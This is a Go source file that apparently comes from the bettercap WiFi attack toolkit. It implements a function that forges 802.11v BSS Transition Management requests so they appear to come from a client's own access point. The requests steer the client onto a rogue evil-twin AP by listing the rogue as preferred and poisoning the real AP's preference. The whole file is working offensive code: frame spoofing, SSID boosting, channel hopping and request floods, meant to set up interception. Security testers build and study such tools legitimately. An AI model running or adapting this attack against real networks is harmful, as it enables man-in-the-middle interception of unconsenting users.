//go:build linux

package wifi

import (
	"fmt"
	"net"
	"time"

	"github.com/bettercap/bettercap/v2/network"
	"github.com/bettercap/bettercap/v2/packets"
)

// rogueBTM steers a client to the rogue AP with 802.11v BSS Transition
// Management requests, spoofed as sent by its current access point. Clients
// accept unsolicited requests when the source is their BSSID and PMF is not
// negotiated (wpa_supplicant wnm_sta.c; iOS honors them via carrier/enterprise
// optimized roaming; Android blocklists the current BSS when disassociation
// is imminent). The candidate list is abridged and contains only the rogue
// (preferred) and the real AP (poisoned with preference 0), so roam selection
// has nowhere else to go. The rogue must be impersonating the AP's SSID:
// transition candidates are roamed to within the current ESS.
func (mod *WiFiModule) rogueBTM(clientMac string, apMac string) error {
	if !mod.rogue.running.Load() || mod.rogue.ap == nil || mod.rawTransport == nil {
		return errNotRunning
	}

	client, err := net.ParseMAC(network.NormalizeMac(clientMac))
	if err != nil {
		return fmt.Errorf("could not parse client MAC %s: %v", clientMac, err)
	}

	var ap *network.AccessPoint
	if apMac != "" {
		for _, candidate := range mod.Session.WiFi.List() {
			if candidate.BSSID() == network.NormalizeMac(apMac) {
				ap = candidate
				break
			}
		}
		if ap == nil {
			return fmt.Errorf("%s is an unknown BSSID (run wifi.recon first)", apMac)
		}
	} else {
		// find the access point this client is associated to
		for _, candidate := range mod.Session.WiFi.List() {
			if _, found := candidate.Get(client.String()); found {
				ap = candidate
				break
			}
		}
		if ap == nil {
			return fmt.Errorf("client %s is not associated to any known access point", clientMac)
		}
	}

	apBSSID, err := net.ParseMAC(ap.BSSID())
	if err != nil {
		return err
	}
	apChannel := network.Dot11Freq2Chan(ap.Snapshot().Frequency)
	ourChannel := mod.rogue.ap.Channel()

	if apChannel != ourChannel && !mod.ibssShadow {
		return fmt.Errorf("the rogue is on channel %d and %s on channel %d, and there is no IBSS shadow to move between them", ourChannel, apMac, apChannel)
	}

	prefRogue := uint8(255)
	prefReal := uint8(0)
	candidates := []packets.Dot11NeighborReport{
		{BSSID: mod.rogue.ap.BSSID(), Channel: ourChannel, Preference: &prefRogue},
		{BSSID: apBSSID, Channel: apChannel, Preference: &prefReal},
	}

	// the client must find our impersonation the moment it scans: beacon the
	// target SSID at full rate and answer it first to broadcast probes
	mod.rogue.ap.BoostSSID(ap.ESSID())

	mod.Info("requesting %s transition from %s to %s ...", client, apBSSID, mod.rogue.ap.BSSID())
	// one move per direction: IBSS joins are slow (~300ms of phy churn each),
	// so the old 12-burst pattern spent more time mid-join than steering. A
	// single continuous flood is enough for the client to react; the inner
	// gates cut it the moment it (or anyone else) starts engaging us.
	// When the caller already placed the shadow on the AP's channel (the
	// autosteer loop owns the position then), flood in place and leave the
	// phy there: what the caller sends next (deauth) must ride this channel.
	sent := 0
	start := time.Now()
	move := mod.ibssShadow && apChannel != ourChannel && mod.ibssShadowChannel != apChannel
	if move {
		if err := mod.joinIBSSShadow(apChannel, nil); err != nil {
			mod.Warning("could not move to channel %d: %v", apChannel, err)
			move = false
		}
	}
	for i := uint16(0); i < 20 && mod.rogue.running.Load(); i++ {
		// the client is answering: stop immediately and let it complete;
		// same when ANY other client is mid-engagement: the burst moved the
		// phy off our channel and would eat its frames
		if mod.rogue.ap.ClientActiveSince(client, start) || mod.rogue.ap.AnyClientEngaging(10*time.Second) {
			mod.Debug("a client is engaging us, stopping the BTM burst")
			break
		}
		if err, pkt := packets.NewDot11BTMRequest(client, apBSSID, byte(i)+1,
			packets.BTMModePreferredCandidateList|packets.BTMModeAbridged|packets.BTMModeDisassociationImminent,
			30, 255, candidates, i); err == nil {
			if serr := mod.rawTransport.SendBestEffort(pkt); serr != nil {
				mod.Debug("could not send BTM request: %v", serr)
			} else {
				sent++
			}
		}
		time.Sleep(50 * time.Millisecond)
	}
	if move {
		if err := mod.joinIBSSShadow(ourChannel, nil); err != nil {
			mod.Warning("could not move back to channel %d: %v", ourChannel, err)
		}
	}
	mod.Debug("sent %d BTM requests to %s", sent, client)
	return nil
}
